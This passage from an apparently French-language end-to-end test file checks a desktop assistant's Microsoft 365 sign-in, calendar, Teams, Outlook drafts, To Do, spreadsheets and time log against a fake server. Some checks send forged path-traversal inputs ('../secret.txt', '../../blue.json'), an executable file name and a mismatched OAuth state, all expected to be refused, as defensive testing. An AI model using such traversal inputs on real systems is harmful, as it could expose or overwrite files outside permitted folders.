          'la carte du rangement telle que dessinée : un type se déplie sur ses fichiers, un fichier décoché reste où il est (« 1 sur 2 », la case « en partie », « Ranger 6 fichiers ») ; à la fin, son pied dit le bilan et le temps, chaque ligne ce qu\'elle a rangé ; « Annuler » remet tout ; rien ne part', { sousD, teteG, typesG, partielG, r, piedG, resteG, offertG, revenuG, bureau: fs.readdirSync(bur) });
      }
      /* un poste dont le dossier Bureau ne se trouve pas : app.getPath('desktop') y lève (la machine Windows de la CI, le
         13/11/2026 : la page ne recevait plus ses réglages, et Blue ne se montait plus dans le paquet). Blue répond quand
         même, et « Permettre » dit que le dossier est introuvable */
      await app.evaluate(({ app }) => { global.__bureauDit = process.env.BLUE_BUREAU_BUREAU; delete process.env.BLUE_BUREAU_BUREAU; global.__getPath = app.getPath; app.getPath = n => { if (n === 'desktop') throw new Error('Failed to get \'desktop\' path'); return global.__getPath.call(app, n); }; });
      let sansBureau = {};
      try {
        sansBureau = await page.evaluate(async () => {
          const x = {};
          try { x.config = (await window.bureau.config()).bureau; } catch (e) { x.config = 'erreur : ' + String(e && e.message || e); }
          try { await window.bureau.dossierBureau.permettre(); x.permettre = 'accepté'; } catch (e) { x.permettre = String(e && e.message || e); }
          return x;
        });
      } finally { await app.evaluate(({ app }) => { app.getPath = global.__getPath; process.env.BLUE_BUREAU_BUREAU = global.__bureauDit; }); }
      chk(sansBureau.config === -1 && /le dossier Bureau est introuvable sur ce poste/.test(sansBureau.permettre || ''),
        'sur un poste sans dossier Bureau, Blue reçoit quand même ses réglages (il démarre), et « Permettre » dit que le dossier est introuvable', sansBureau);
      reglage();
    }

    console.log('═══ MICROSOFT 365 : LA CONNEXION, LE VRAI CALENDRIER, UNE RÉUNION CRÉÉE, UN BROUILLON');
    {
      /* l'application de l'organisation réglée dans blue.json ; le faux Microsoft tient la page de connexion (l'essai
         joue le navigateur), l'échange des jetons et Graph. Rien du compte ne part vers l'IA, ni vers Claude. */
      const avantIA = recus.length, avantClaude = claude.requetes.length;
      const etatMS = () => page.evaluate(() => window.bureau.microsoft.etat()).catch(e => ({ erreur: String(e && e.message || e) }));
      const connexions = () => app.evaluate(() => ((global.blueEtat.microsoft || {}).connexions || []).slice()), ouverts = () => app.evaluate(() => global.blueEtat.ouverts.slice());
      const lesReps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const cliquerGeste = lb => page.evaluate(lb => { const x = [...document.querySelectorAll('#blueIle .blue-rep [data-href]')].filter(y => y.textContent.startsWith(lb)).pop(); if (x) x.click(); return !!x; }, lb);
      ms.demandes.length = 0; ms.jetons.length = 0; ms.crees.length = 0; ms.brouillons.length = 0; ms.valide = ''; ms.renouv = '';
      /* le calendrier de Microsoft, demain : une réunion Teams à 16 h 10, un jour entier, une réunion annulée */
      const dm = new Date(); dm.setDate(dm.getDate() + 1); dm.setHours(16, 10, 0, 0);
      const d16 = dm.getTime(), isoG = t => new Date(t).toISOString().slice(0, 19) + '.0000000', jourG = j => { const d = new Date(d16 + j * 864e5); return d.getFullYear() + '-' + String(d.getMonth() + 1).padStart(2, '0') + '-' + String(d.getDate()).padStart(2, '0') + 'T00:00:00.0000000'; };
      ms.evenements = [
        { subject: 'Revue de projet', start: { dateTime: isoG(d16), timeZone: 'UTC' }, end: { dateTime: isoG(d16 + 36e5), timeZone: 'UTC' }, isAllDay: false, location: { displayName: 'Salle Nord' }, organizer: { emailAddress: { address: 'chef@exemple.fr' } }, attendees: [{ emailAddress: { address: 'paul@exemple.fr' } }], onlineMeeting: { joinUrl: 'https://teams.microsoft.com/l/meetup-join/revue' } },
        { subject: 'Salon des métiers', start: { dateTime: jourG(0), timeZone: 'UTC' }, end: { dateTime: jourG(1), timeZone: 'UTC' }, isAllDay: true },
        { subject: 'Réunion annulée', isCancelled: true, start: { dateTime: isoG(d16 + 2 * 36e5), timeZone: 'UTC' }, end: { dateTime: isoG(d16 + 3 * 36e5), timeZone: 'UTC' } }];
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      /* sans réglage : il dit quoi régler, rien ne s'ouvre ; réglé : une carte, puis le navigateur */
      const sansReglage = await dire('Connecte-moi à Microsoft 365'), e0 = await etatMS();
      reglage({ microsoft: { client: MS_CLIENT, locataire: 'exemple.onmicrosoft.com' } });
      const carteC = await dire('Connecte-moi à Microsoft 365'), avantOk = (await connexions()).length;
      await confirmer();
      let adresse = ''; for (let i = 0; i < 40 && !adresse; i++) { adresse = (await connexions()).pop() || ''; if (!adresse) await attendre(150); }
      let ua = null; try { ua = new URL(adresse); } catch (e) { }
      const qa = ua ? ua.searchParams : new URLSearchParams(), retour = qa.get('redirect_uri') || 'http://localhost:9'; ms.challenge = qa.get('code_challenge') || '';
      const ditOuvert = (await lesReps()).pop() || '';
      const faux1 = await obtenir(retour + '/?code=' + ms.code + '&state=nimporte'), bon = await obtenir(retour + '/?code=' + ms.code + '&state=' + encodeURIComponent(qa.get('state') || ''));
      /* le signal, une fois écrit en entier (Blue écrit ses phrases peu à peu) */
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Vous êtes connecté à Microsoft 365 \(Awa Koffi\)[^]*toujours après une carte\./.test(x.textContent)) && !window.blue.ile.engine.parle, null, { timeout: 20000, polling: 200 }).catch(() => {});
      await attendre(800);
      const e1 = await etatMS(), signalC = (await lesReps()).filter(t => /Vous êtes connecté à Microsoft 365/.test(t)).pop() || '';
      let surDisque = null; try { surDisque = fs.readFileSync(path.join(donnees, 'microsoft.jeton')); } catch (e) { }
      chk(/il faut l'application que votre organisation enregistre/.test(sansReglage) && e0.regle === false && e0.connecte === false
        && /Je vous connecte à Microsoft 365 \?/.test(carteC) && /je ne vois pas votre mot de passe/.test(carteC) && avantOk === 0 && !!ua && ua.pathname === '/login/exemple.onmicrosoft.com/oauth2/v2.0/authorize' && qa.get('client_id') === MS_CLIENT && qa.get('code_challenge_method') === 'S256' && /^http:\/\/localhost:\d+$/.test(retour)
        && /Votre navigateur s'ouvre/.test(ditOuvert) && faux1.statut === 400 && bon.statut === 200 && e1.connecte === true && !!e1.compte && e1.compte.nom === 'Awa Koffi' && /Vous êtes connecté à Microsoft 365 \(Awa Koffi\)/.test(signalC)
        && (surDisque ? e1.garde === true && !surDisque.includes('renouvellement') && !surDisque.includes('acces-') : e1.garde === false && /jusqu'à la fermeture de Blue/.test(signalC)) && !/acces-|renouvellement-/.test(JSON.stringify(e1)) && recus.length === avantIA,
        '« connecte-moi à Microsoft 365 » : sans réglage, il dit quoi régler ; réglé, une carte, puis le navigateur s\'ouvre sur la page de Microsoft (code d\'autorisation, PKCE) ; un retour au mauvais « state » est refusé ; le bon connecte, et Blue le dit ; le jeton gardé sur le poste est chiffré (ou pas gardé du tout), et la page n\'en voit aucun',
        { sansReglage, e0, carteC: carteC.slice(0, 120), avantOk, adresse: adresse.slice(0, 160), ditOuvert, faux1: faux1.statut, bon: bon.statut, e1, signalC, surDisque: surDisque ? surDisque.length : null });
      /* le vrai calendrier : lu chez Microsoft, en UTC, mêlé à l'agenda du poste ; « rejoins » ouvre son lien Teams */
      const jetonC = ms.valide, demain = await dire('Qu\'est-ce que j\'ai demain ?');
      const vue = ms.demandes.find(x => x.chemin === '/me/calendarView') || {};
      const rejoint = await dire('Rejoins ma réunion de 16h10'), ouvertR = (await ouverts()).pop();
      chk(/Revue de projet/.test(demain) && /Salle Nord/.test(demain) && /Salon des métiers/.test(demain) && !/annulée/i.test(demain) && vue.jeton === jetonC && vue.prefer === 'outlook.timezone="UTC"' && /startDateTime=\d{4}-\d\d-\d\dT/.test(vue.requete || '')
        && /J'ouvre « Revue de projet » \(teams\.microsoft\.com\)/.test(rejoint) && ouvertR === 'https://teams.microsoft.com/l/meetup-join/revue' && recus.length === avantIA,
        'connecté, « qu\'est-ce que j\'ai demain ? » lit le vrai calendrier chez Microsoft (ses rendez-vous, un jour entier, sans la réunion annulée), et « rejoins ma réunion » ouvre son lien Teams ; rien ne part vers l\'IA',
        { demain, vue: { jeton: vue.jeton === jetonC, prefer: vue.prefer, requete: (vue.requete || '').slice(0, 120) }, rejoint, ouvertR });
      /* une réunion Teams : après la même carte, elle est créée dans le calendrier ; « Annuler » la retire */
      const avantCree = ms.demandes.length;
      const carteR = await dire('Planifie une réunion Teams demain à 9h avec paul@exemple.fr sur le budget'), rienAvant = !ms.demandes.slice(avantCree).some(x => x.methode !== 'GET');
      await confirmer(); const faite = await lireFin(/est dans votre calendrier/);
      const cp = (ms.demandes.find(x => x.methode === 'POST' && x.chemin === '/me/events') || { corps: {} }).corps || {}, idCree = (ms.crees[0] || {}).id;
      const d9 = new Date(); d9.setDate(d9.getDate() + 1); d9.setHours(9, 0, 0, 0);
      await cliquerGeste('La voir dans Outlook'); await attendre(500); const ouvertO = (await ouverts()).pop();
      const boutonA = await cliquerAnnuler(), annulee = await lireFin(/Annulé : /), sup = ms.demandes.find(x => x.methode === 'DELETE') || {};
      const forge = await page.evaluate(async () => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.reunion.retirer('evt-inconnu')), await essai(() => window.bureau.microsoft.ouvrir('evt-inconnu', 'lien'))]; });
      chk(/Je crée cette réunion Teams dans votre calendrier Microsoft 365 \? L'invité recevra l'invitation, avec son lien\./.test(carteR) && rienAvant && /C'est fait : la réunion Teams est dans votre calendrier, et l'invitation est partie\./.test(faite)
        && !!cp.start && cp.start.dateTime === d9.toISOString().slice(0, 19) && cp.start.timeZone === 'UTC' && cp.end.dateTime === new Date(d9.getTime() + 36e5).toISOString().slice(0, 19) && cp.isOnlineMeeting === true && cp.onlineMeetingProvider === 'teamsForBusiness'
        && JSON.stringify(cp.attendees) === JSON.stringify([{ emailAddress: { address: 'paul@exemple.fr' }, type: 'required' }]) && /budget/i.test(cp.subject || '') && !!idCree && ouvertO === 'https://outlook.office365.com/owa/?itemid=' + idCree
        && !!boutonA && /Annulé : la réunion « .+ » est retirée de votre calendrier, et les invités en sont prévenus\./.test(annulee) && ms.crees.length === 0 && sup.chemin === '/me/events/' + idCree && forge.every(x => x === 'refusé') && recus.length === avantIA,
        'connecté, « planifie une réunion Teams … » : la même carte, rien avant « Créer » ; puis la réunion est créée dans le calendrier (en ligne, en UTC, son invité), et se voit dans Outlook ; « Annuler » la retire ; le processus principal ne retire et n\'ouvre que ce qu\'il vient de créer',
        { carteR, rienAvant, faite, cp, idCree, ouvertO, boutonA, annulee, restent: ms.crees.length, sup: sup.chemin, forge });
      /* un courriel : le brouillon se pose dans la boîte, pièce jointe comprise, et s'ouvre ; jamais envoyé. Le jeton
         d'accès, refusé entre-temps, est renouvelé sans rien demander. Une pièce de plus de 3 Mo (18/11/2026) : par une
         session de téléversement, en morceaux, sans le jeton de Blue (l'adresse de la session porte son droit). */
      const grosMs = Buffer.alloc(7000000); for (let i = 0; i < grosMs.length; i++) grosMs[i] = i % 251;
      fs.writeFileSync(path.join(docs, 'rapport-ms.txt'), 'Le rapport du mois.\n'); fs.writeFileSync(path.join(docs, 'gros-ms.pdf'), grosMs);
      ms.valide = 'périmé'; const nJ = ms.jetons.length;
      const carteM = await dire('Envoie un mail à paul@exemple.fr avec rapport-ms.txt en pièce jointe : objet Rapport, message Bonjour Paul, voici le rapport'), avantM = ms.brouillons.length;
      await confirmer(); const pose = await lireFin(/Le brouillon est dans votre boîte Outlook/);
      const br = ms.brouillons[0] || { message: {}, pieces: [] }, ouvertB = (await ouverts()).pop(), renouveles = ms.jetons.slice(nJ).map(x => x.grant_type).join();
      ms.envois.length = 0;
      await dire('Envoie gros-ms.pdf à paul@exemple.fr'); await confirmer(); await repFinie(/Le brouillon est dans votre boîte Outlook/, 20000);
      const lourd = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), dernierC = await app.evaluate(() => (global.blueEtat.courriels || []).slice(-1)[0] || {});
      const grosB = ms.brouillons[1] || { pieces: [] }, grosP = grosB.pieces[0] || {}, sessionP = ms.demandes.find(x => /createUploadSession$/.test(x.chemin)) || { corps: {} };
      chk(/Je pose ce message dans vos brouillons Outlook/.test(carteM) && avantM === 0 && /Le brouillon est dans votre boîte Outlook, et il s'ouvre : relisez-le, puis envoyez-le\./.test(pose)
        && br.message.subject === 'Rapport' && !!br.message.body && br.message.body.contentType === 'text' && /Bonjour Paul, voici le rapport/.test(br.message.body.content || '') && JSON.stringify(br.message.toRecipients) === JSON.stringify([{ emailAddress: { address: 'paul@exemple.fr' } }])
        && br.pieces.length === 1 && br.pieces[0].name === 'rapport-ms.txt' && Buffer.from(br.pieces[0].contentBytes || '', 'base64').toString() === 'Le rapport du mois.\n' && ouvertB === 'https://outlook.office365.com/owa/?ItemID=' + br.id
        && renouveles === 'refresh_token' && !ms.demandes.some(x => /send/i.test(x.chemin)) && /Le brouillon est dans votre boîte Outlook/.test(lourd) && dernierC.ou === 'microsoft' && ms.brouillons.length === 2
        && grosP.name === 'gros-ms.pdf' && grosP.recu === 7000000 && grosP.morceaux === 3 && grosP.empreinte === require('crypto').createHash('sha1').update(grosMs).digest('hex') && JSON.stringify(sessionP.corps) === JSON.stringify({ AttachmentItem: { attachmentType: 'file', name: 'gros-ms.pdf', size: 7000000 } })
        && ms.envois.length === 3 && ms.envois.every(x => x.auth === '') && ms.envois[0].plage === 'bytes 0-3276799/7000000' && ms.envois[2].plage === 'bytes 6553600-6999999/7000000' && recus.length === avantIA,
        'connecté, un courriel : après la carte, le brouillon se pose dans la boîte Outlook avec sa pièce jointe et s\'ouvre ; rien n\'est envoyé ; un jeton d\'accès refusé est renouvelé sans rien demander ; une pièce de plus de 3 Mo passe par une session de téléversement, en trois morceaux, sans le jeton de Blue, et arrive entière',
        { carteM, avantM, pose, message: br.message, pieces: br.pieces.map(x => x.name), ouvertB, renouveles, lourd, dernierC: dernierC.ou, brouillons: ms.brouillons.length, grosP, session: sessionP.corps, envois: ms.envois });
      /* To Do (18/11/2026) : « mes tâches », « ajoute à mes tâches : … » (une carte ; « Annuler » la retire), « marque la
         tâche « … » comme faite » (une carte) ; le processus principal ne coche que ce qu'il a montré */
      const dmT = new Date(); dmT.setDate(dmT.getDate() + 1); const jourT = dmT.getFullYear() + '-' + String(dmT.getMonth() + 1).padStart(2, '0') + '-' + String(dmT.getDate()).padStart(2, '0');
      ms.taches = [{ id: 'tache-a', title: 'Relire le contrat', status: 'notStarted', importance: 'high', dueDateTime: { dateTime: jourT + 'T00:00:00.0000000', timeZone: 'UTC' } }, { id: 'tache-b', title: 'Commander des cartouches', status: 'notStarted', importance: 'normal' }, { id: 'tache-c', title: 'Déjà faite', status: 'completed' }];
      const mesT = await dire('Mes tâches'), gestesT = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('[data-demander]').length);
      const avantAj = ms.taches.length, carteAj = await dire('Ajoute à mes tâches : appeler le notaire demain'), rienAj = ms.taches.length === avantAj;
      const finAj = await confirmer(), creeT = ms.taches.find(x => x.title === 'Appeler le notaire') || {};
      const annAj = await cliquerAnnuler(); await lireFin(/Annulé : /);
      const carteF = await dire('Marque la tâche « Relire le contrat » comme faite'); const finF = await confirmer();
      const forgeT = await page.evaluate(async () => { const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } }; return [await essai(() => window.bureau.taches.terminer('tache-zz')), await essai(() => window.bureau.taches.retirer('tache-b'))]; });
      chk(/Vos tâches :[^]*Relire le contrat, pour demain \(importante\)[^]*Commander des cartouches/.test(mesT) && !/Déjà faite/.test(mesT) && gestesT === 2
        && /J'ajoute cette tâche à To Do \?/.test(carteAj) && /pour /.test(carteAj) && rienAj && /C'est fait : « Appeler le notaire » est dans vos tâches \(Tâches\)\./.test(finAj) && !!creeT.dueDateTime && creeT.dueDateTime.dateTime === jourT + 'T00:00:00'
        && !!annAj && !ms.taches.some(x => x.title === 'Appeler le notaire')
        && /Je coche cette tâche comme faite dans To Do \?/.test(carteF) && /C'est fait : « Relire le contrat » est cochée\./.test(finF) && (ms.taches.find(x => x.id === 'tache-a') || {}).status === 'completed' && forgeT.every(x => x === 'refusé') && recus.length === avantIA,
        'connecté, To Do : « mes tâches » lit les tâches en cours (l\'échéance, l\'importance, « Fait » au bout de chaque ligne) ; « ajoute à mes tâches : … demain » montre une carte, puis la crée avec son échéance, et « Annuler » la retire ; « marque la tâche « … » comme faite » la coche après sa carte ; le processus principal refuse une tâche qu\'il n\'a pas montrée ou pas créée ; rien ne part vers l\'IA',
        { mesT, gestesT, carteAj, rienAj, finAj, creeT, annAj, carteF, finF, taches: ms.taches.map(x => [x.title, x.status]), forgeT });
      /* les disponibilités : un jour de semaine à venir ; Paul est pris de 9 h à 11 h ; une adresse inconnue est dite */
      const jD = new Date(); jD.setDate(jD.getDate() + 1); while (jD.getDay() === 0 || jD.getDay() === 6) jD.setDate(jD.getDate() + 1);
      const isoD = h => { const d = new Date(jD); d.setHours(h, 0, 0, 0); return d.toISOString().slice(0, 19) + '.0000000'; }, jourDit = String(jD.getDate()).padStart(2, '0') + '/' + String(jD.getMonth() + 1).padStart(2, '0');
      ms.occupe = { 'paul@exemple.fr': [{ status: 'busy', start: { dateTime: isoD(9), timeZone: 'UTC' }, end: { dateTime: isoD(11), timeZone: 'UTC' } }] };
      const nD = ms.demandes.length, dispo = await dire('Quand paul@exemple.fr et zoe@exemple.fr sont-ils libres le ' + jourDit + ' ?');
      const gs = ms.demandes.slice(nD).find(x => x.chemin === '/me/calendar/getSchedule') || { corps: {} }, gestesD = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('[data-demander]')].map(x => x.dataset.demander));
      const dispo2 = await dire('Trouve un créneau de 30 minutes avec paul@exemple.fr et inconnu@exemple.fr le ' + jourDit);
      chk(/Les créneaux de 1 h où vous et paul@exemple\.fr et zoe@exemple\.fr êtes libres :[^]*de 11:00 à 12:00[^]*de 12:00 à 13:00/.test(dispo) && !/de 09:00|de 10:00/.test(dispo)
        && JSON.stringify((gs.corps || {}).schedules) === JSON.stringify(['awa.koffi@exemple.fr', 'paul@exemple.fr', 'zoe@exemple.fr']) && gs.prefer === 'outlook.timezone="UTC"' && (gs.corps || {}).availabilityViewInterval === 30
        && gestesD.length === 2 && gestesD[0] === 'Planifie une réunion Teams le ' + jourDit + ' à 11h avec paul@exemple.fr, zoe@exemple.fr'
        && /Les créneaux de 30 min où vous et paul@exemple\.fr et inconnu@exemple\.fr êtes libres :[^]*de 11:00 à 11:30/.test(dispo2) && /Je n'ai pas pu lire l'agenda de inconnu@exemple\.fr/.test(dispo2) && recus.length === avantIA,
        'connecté, les disponibilités : « quand … sont-ils libres le … ? » demande à Microsoft les agendas (la personne comprise, en UTC) et propose les créneaux où tous sont libres, aux heures de bureau, chacun avec « Planifier » ; une durée se dit (30 minutes) ; une adresse que Microsoft ne connaît pas est dite, pas comptée ; rien ne part vers l\'IA',
        { dispo, schedules: (gs.corps || {}).schedules, prefer: gs.prefer, gestesD, dispo2 });
      ms.taches = []; ms.occupe = {};
      /* se déconnecter : l'accès gardé est oublié ; une réunion se prépare de nouveau dans Teams */
      const carteD = await dire('Déconnecte-moi de Microsoft 365'); await confirmer(); const ditD = await lireFin(/je ne suis plus connecté à Microsoft 365/), e2 = await etatMS(), nG = ms.demandes.length;
      const carteT = await dire('Planifie une réunion Teams demain à 11h avec paul@exemple.fr sur les congés');
      await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500);
      chk(/Je vous déconnecte de Microsoft 365 \(Awa Koffi\) \?/.test(carteD) && /je ne suis plus connecté à Microsoft 365/.test(ditD) && e2.connecte === false && !fs.existsSync(path.join(donnees, 'microsoft.jeton')) && /J'ouvre Teams sur cette réunion, déjà remplie/.test(carteT) && ms.demandes.length === nG
        && recus.length === avantIA && claude.requetes.length === avantClaude,
        '« déconnecte-moi de Microsoft 365 » : une carte, puis l\'accès gardé sur le poste est oublié ; une réunion se prépare de nouveau dans Teams, et plus rien ne part vers Microsoft ; de toute cette partie, rien n\'est parti vers l\'IA',
        { carteD, ditD, e2, carteT, graph: ms.demandes.length - nG, ia: recus.length - avantIA });
      reglage(); ms.evenements = []; try { fs.unlinkSync(path.join(docs, 'rapport-ms.txt')); fs.unlinkSync(path.join(docs, 'gros-ms.pdf')); } catch (e) { }
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
    }

    console.log('═══ LES TABLEAUX (EXCEL, .CSV) ET LE CARNET DE BORD');
    {
      /* lus et calculés par le processus principal ; une carte avant d'écrire ; rien ne part vers l'IA */
      let T = null; try { T = require(path.join(__dirname, '..', 'bureau', 'tableur.cjs')); } catch (e) { }
      const avantIA = recus.length, lu = n => { try { return T.lireXlsx(fs.readFileSync(f(n))).feuilles[0].lignes; } catch (e) { return null; } };
      fs.writeFileSync(f('ventes.csv'), 'Produit;Montant;Qté\r\nStylos;1 234,50 €;3\r\nCahiers;200;10\r\n');
      if (T) fs.writeFileSync(f('suivi.xlsx'), T.ecrireXlsx([['Date', 'Client', 'Montant'], ['12/11', 'Dupont', 1200], ['13/11', 'Awa', 300.5]], { entete: true, feuille: 'Suivi' }));
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const total = await dire('Quel est le total de la colonne Montant de ventes.csv ?');
      const moyenne = await dire('Quelle est la moyenne de la colonne C de suivi.xlsx ?');
      const combien = await dire('Combien de lignes dans suivi.xlsx ?');
      const contient = await dire('Que contient suivi.xlsx ?');
      const inconnue = await dire('Quel est le total de la colonne Remise de suivi.xlsx ?');
      chk(/Dans « ventes\.csv », le total de la colonne B \(« Montant »\) est 1\u202f434,5, sur 2 valeurs\./.test(total) && /Dans « suivi\.xlsx », la moyenne de la colonne C \(« Montant »\) est 750,25, sur 2 valeurs\./.test(moyenne)
        && /« suivi\.xlsx » a 2 lignes sous sa ligne de titres, sur 3 colonnes\./.test(combien) && /« suivi\.xlsx » : la feuille « Suivi », 3 lignes sur 3 colonnes \(Date, Client, Montant\)\./.test(contient)
        && /je ne trouve pas la colonne « Remise » ; ses titres : Date, Client, Montant/.test(inconnue) && recus.length === avantIA,
        'un tableau se lit et se calcule sur le poste : le total d\'une colonne dite par son titre (un .csv, ses nombres à la française), la moyenne d\'une colonne dite par sa lettre (un classeur Excel), son nombre de lignes, ce qu\'il contient ; une colonne inconnue est dite, avec les titres ; rien ne part',
        { total, moyenne, combien, contient, inconnue });
      /* fabriquer : depuis un .csv, depuis ce qui est copié ; ajouter une ligne, puis « Annuler » */
      const carteX = await dire('Transforme ventes.csv en Excel'), avantX = fs.existsSync(f('ventes.xlsx')); await confirmer(); await lireFin(/« ventes\.xlsx » est créé/);
      const luX = lu('ventes.xlsx');
      await app.evaluate(({ clipboard }) => clipboard.writeText('Nom\tÂge\nAwa\t31\nPaul\t45'));
      const carteC = await dire('Fais un tableau Excel de ce que j\'ai copié'); await confirmer(); await lireFin(/« Tableau\.xlsx » est créé/);
      const luC = lu('Tableau.xlsx');
      const carteA = await dire('Ajoute à suivi.xlsx : 14/11, Martin & fils, 1 800,50'), avantA = (lu('suivi.xlsx') || []).length;
      await confirmer(); const ajoutee = await lireFin(/de « suivi\.xlsx » est écrite/), luA = lu('suivi.xlsx') || [];
      const boutonT = await cliquerAnnuler(), annuleT = await lireFin(/Annulé : /), apresT = (lu('suivi.xlsx') || []).length;
      const forgeT = await page.evaluate(async () => {
        const essai = async g => { try { await g(); return 'accepté'; } catch (e) { return 'refusé'; } };
        return [await essai(() => window.bureau.tableur.resume({ r: 0, p: '../secret.txt' })), await essai(() => window.bureau.tableur.resume({ r: 0, p: 'existant.txt' })), await essai(() => window.bureau.tableur.creer({ lignes: [['a']], nom: 'outil.exe', dossier: { r: 0, p: '' } })),
          await essai(() => window.bureau.tableur.creer({ lignes: [['a']], nom: 'x.xlsx', dossier: { r: 0, p: '../ailleurs' } })), await essai(() => window.bureau.tableur.remettre({ r: 0, p: 'suivi.xlsx' }, '../../blue.json')), await essai(() => window.bureau.tableur.ajouter({ r: 0, p: 'suivi.xlsx' }, [{ a: 1 }]))];
      }).catch(e => [String(e && e.message || e)]);
      chk(/Je crée ce classeur Excel dans Documents \?/.test(carteX) && /3 lignes, 3 colonnes · depuis « ventes\.csv »/.test(carteX) && !avantX && JSON.stringify(luX) === JSON.stringify([['Produit', 'Montant', 'Qté'], ['Stylos', 1234.5, 3], ['Cahiers', 200, 10]])
        && /3 lignes, 2 colonnes · depuis ce que vous avez copié/.test(carteC) && JSON.stringify(luC) === JSON.stringify([['Nom', 'Âge'], ['Awa', 31], ['Paul', 45]])
        && /J'ajoute cette ligne à la fin de « suivi\.xlsx » \?/.test(carteA) && /14\/11 \| Martin & fils \| 1 800,50/.test(carteA) && avantA === 3 && /la ligne 4 de « suivi\.xlsx » est écrite/.test(ajoutee) && JSON.stringify(luA[3]) === JSON.stringify(['14/11', 'Martin & fils', 1800.5]) && luA.length === 4
        && !!boutonT && /Annulé : « suivi\.xlsx » a retrouvé sa version d'avant\./.test(annuleT) && apresT === 3 && forgeT.length === 6 && forgeT.every(x => x === 'refusé') && recus.length === avantIA,
        'un classeur Excel se fabrique après une carte, depuis un .csv ou depuis ce qui est copié (rien avant « Créer ») ; une ligne s\'ajoute à un classeur existant après sa carte, et « Annuler » remet la version d\'avant ; le processus principal refuse un chemin qui sort, un fichier qui n\'est pas un tableau, un programme, une version qui n\'est pas la sienne',
        { carteX, avantX, luX, carteC, luC, carteA, ajoutee, luA, boutonT, annuleT, apresT, forgeT });
      /* le carnet de bord : le temps par dossier ; l'essai recule l'heure de début dans le fichier du carnet (depuis maintenant :
         sur le Windows de la CI, « Sur quoi je travaille ? » s'écrit en plusieurs secondes), puis, avant l'export, ramène chaque
         période à ses minutes : l'export compte en centièmes d'heure, et 80 min plus 6 s y font 1,34 (14/11/2026) */
      const carnet = path.join(donnees, 'carnet.json'), reculer = min => { const c = JSON.parse(fs.readFileSync(carnet, 'utf8')); c.courant.debut = Date.now() - min * 60000; fs.writeFileSync(carnet, JSON.stringify(c)); };
      const auxMinutes = () => { const c = JSON.parse(fs.readFileSync(carnet, 'utf8')); c.entrees.forEach(x => { x.fin = x.debut + Math.round((x.fin - x.debut) / 60000) * 60000; }); fs.writeFileSync(carnet, JSON.stringify(c)); };
      const rienEnCours = await dire('J\'arrête'), avantCarnet = recus.length;
      const debut = await dire('Je commence le dossier Martin'); let quoi = '', fin1 = '', debut2 = '', fin2 = '', semaine = '', carteE = '';
      try {
        quoi = await dire('Sur quoi je travaille ?'); reculer(80); fin1 = await dire('J\'arrête');
        debut2 = await dire('Je travaille sur le projet Alpha'); reculer(30); fin2 = await dire('Pause');
        semaine = await dire('Mon carnet de bord de la semaine');
        auxMinutes(); carteE = await dire('Exporte mon carnet de bord de la semaine'); await confirmer(); await lireFin(/« Carnet de bord semaine du [\d-]+\.xlsx » est dans Documents\./);
      } catch (e) { quoi = quoi || String(e && e.message || e); }
      const exporte = fs.readdirSync(docs).find(n => /^Carnet de bord semaine du .*\.xlsx$/.test(n)) || '', luE = (exporte && lu(exporte)) || [];
      chk(!/C'est noté/.test(rienEnCours) && /C'est noté : vous travaillez sur « Martin » depuis \d\d:\d\d\./.test(debut) && /Vous travaillez sur « Martin » depuis/.test(quoi) && /C'est noté : 1 h 20 sur « Martin »\./.test(fin1)
        && /vous travaillez sur « Alpha »/.test(debut2) && /C'est noté : 30 min sur « Alpha »\./.test(fin2) && /Cette semaine :\n• Martin, 1 h 20\n• Alpha, 30 min\nEn tout, 1 h 50\./.test(semaine)
        && /J'exporte votre carnet de bord \(cette semaine\) en classeur Excel/.test(carteE) && /2 périodes de travail, 2 dossiers, 1 h 50/.test(carteE) && !!exporte && JSON.stringify(luE[0]) === JSON.stringify(['Date', 'Dossier', 'Début', 'Fin', 'Durée (heures)'])
        && luE.some(l => l[1] === 'Martin' && l[4] === 1.33) && luE.some(l => l[1] === 'Alpha' && l[4] === 0.5) && luE.some(l => l[1] === 'Total' && l[4] === 1.83) && recus.length === avantCarnet,
        'le carnet de bord : « je commence le dossier … » note l\'heure, « j\'arrête » ou « pause » referme et dit le temps passé (rien si aucun dossier n\'est en cours) ; le temps par dossier se dit pour la semaine, et s\'exporte en classeur Excel après une carte ; rien ne part',
        { rienEnCours, debut, quoi, fin1, debut2, fin2, semaine, carteE, exporte, luE });
      ['ventes.csv', 'ventes.xlsx', 'suivi.xlsx', 'Tableau.xlsx', exporte].filter(Boolean).forEach(n => { try { fs.unlinkSync(f(n)); } catch (e) { } });
    }

    console.log('═══ LES CONTACTS, ET LA RELANCE');
    {
      /* un carnet sur le poste : un nom vaut une adresse, pour inviter et écrire sans la dicter ; vers l'IA, le nom part masqué */
      const avantIA = recus.length, fContacts = path.join(donnees, 'contacts.json');
      const lesReps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const renoncer = async () => { await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500); };
      const cliquerDemande = lb => page.evaluate(lb => { const x = [...document.querySelectorAll('#blueIle .blue-rep [data-demander]')].filter(y => y.textContent.startsWith(lb)).pop(); if (x) x.click(); return !!x; }, lb);
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const carteC = await dire('Ajoute Paul Martin (paul.martin@exemple.fr) à mes contacts'), avantC = fs.existsSync(fContacts);
      await confirmer(); const note = await lireFin(/« Paul Martin » vaut paul\.martin@exemple\.fr/);
